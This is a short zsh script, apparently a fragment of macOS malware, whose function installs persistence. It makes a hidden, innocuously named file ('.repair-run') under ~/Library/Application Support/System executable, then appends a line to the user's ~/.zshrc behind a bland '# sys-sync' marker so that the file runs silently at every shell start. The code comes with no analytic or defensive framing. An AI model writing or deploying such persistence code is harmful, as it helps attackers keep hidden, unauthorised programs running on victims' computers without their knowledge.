#!/bin/zsh
setup_persist() {
  local helper="$HOME/Library/Application Support/System/.repair-run"
  local zshrc="${HOME}/.zshrc"
  local marker="# sys-sync"
  /bin/chmod 700 "$helper"
  if [[ -f "$zshrc" ]]; then
    /usr/bin/grep -qF "$marker" "$zshrc" 2>/dev/null || {
      print >> "$zshrc" "$marker"
      print >> "$zshrc" "[[ -x "$helper" ]] && "$helper" 2>/dev/null"
    }
  fi
}
